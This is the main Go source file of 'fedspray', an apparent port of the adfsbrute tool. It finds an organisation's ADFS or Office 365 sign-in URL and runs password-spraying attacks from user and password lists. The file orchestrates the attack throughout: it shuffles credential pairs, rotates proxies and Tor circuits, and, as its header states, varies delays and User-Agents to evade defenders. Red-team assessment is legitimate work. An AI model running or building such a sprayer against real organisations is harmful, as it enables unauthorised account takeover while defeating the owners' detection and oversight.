// Command fedspray tests credentials against Active Directory Federation
// Services (ADFS) / Office 365. It discovers an organisation's ADFS sign-in
// URL, then performs low-and-slow password spraying with randomised delays,
// rotating User-Agents and optional proxy/Tor IP rotation to reduce the chance
// of detection by defenders. Results are logged so a run can resume without
// retesting pairs.
//
// fedspray is a Go port and refactor of the "adfsbrute" tool by Ricardo Ruiz
// (ricardojoserf). See the NOTICE file for attribution.
//
// Intended for authorised security assessments only.
package main

import (
	"flag"
	"os"
)

func main() {
	cfg := parseFlags()

	// --target is mandatory for every mode.
	if cfg.Target == "" {
		printError("Error: -t (target domain) is required")
		flag.Usage()
		os.Exit(1)
	}

	// Discovery-only mode: no credentials given, so just resolve and show the
	// ADFS URL, then explain how to launch an actual attack.
	if !cfg.hasCredentials() {
		authURL, err := discoverAuthURL(cfg)
		if err != nil {
			printError("%v", err)
			os.Exit(1)
		}
		printInfo("ADFS url: %s", authURL)
		printWarn("Provide -u/-U (user), -p/-P (password) or -UP (user:password) to run an attack.")
		os.Exit(0)
	}

	validateInputFiles(cfg)

	// Build the pair list, drop already-tested pairs (unless retesting), and
	// optionally shuffle so the request order is not predictable.
	pairs, nUsers, nPasswords, err := buildPairs(cfg)
	if err != nil {
		printError("Could not build credential list: %v", err)
		os.Exit(1)
	}

	if cfg.Retest {
		printWarn("Retest mode: 'already tested' filter disabled - all %d pairs will be retested", len(pairs))
	} else {
		pairs = filterTested(pairs, cfg.LogFile)
	}
	if cfg.Randomize {
		shufflePairs(pairs)
	}

	// Load the proxy list and set up Tor if requested.
	var proxyList []string
	if cfg.ProxyList != "" {
		if proxyList, err = loadLines(cfg.ProxyList); err != nil {
			printError("Could not read proxy list: %v", err)
			os.Exit(1)
		}
	}
	var tor *TorController
	if cfg.TorPassword != "" {
		tor = NewTorController(cfg.TorPassword)
	}

	// Resolve the endpoint to attack (ADFS login URL or ActiveSync).
	authURL, err := discoverAuthURL(cfg)
	if err != nil {
		printError("%v", err)
		os.Exit(1)
	}

	printRunBanner(cfg, authURL, nUsers, nPasswords, len(pairs))

	sprayer := newSprayer(cfg, authURL, proxyList, tor)
	sprayer.Run(pairs)
}

// validateInputFiles mirrors the original's upfront checks: any list option
// given must point at a real file, so the user gets a clear error before the
// run rather than a crash mid-spray.
func validateInputFiles(cfg *Config) {
	checks := []struct {
		path, hint string
	}{
		{cfg.UserList, "Use '-U' with a file of users or '-u' for a single user"},
		{cfg.PasswordList, "Use '-P' with a file of passwords or '-p' for a single password"},
		{cfg.UserPassList, "Use '-UP' with a file of 'username:password' lines"},
		{cfg.ProxyList, "Use '-pl' with a file of proxy URLs"},
	}
	for _, c := range checks {
		if c.path != "" && !isFile(c.path) {
			printError("Error: %s", c.hint)
			os.Exit(1)
		}
	}
}

// isFile reports whether path exists and is a regular file.
func isFile(path string) bool {
	info, err := os.Stat(path)
	return err == nil && !info.IsDir()
}

// printRunBanner shows the resolved configuration before the spray starts.
func printRunBanner(cfg *Config, authURL string, nUsers, nPasswords, nPairs int) {
	printInfo("ADFS url: %s", authURL)
	printInfo("Total users:         %d", nUsers)
	printInfo("Total passwords:     %d", nPasswords)
	printInfo("Total combinations:  %d", nPairs)
	printInfo("Debug mode:          %t", cfg.Debug)
	printInfo("Randomize mode:      %t", cfg.Randomize)
	printInfo("Stop on success:     %t", cfg.StopOnSuccess)
	printInfo("Retest mode:         %t", cfg.Retest)
}
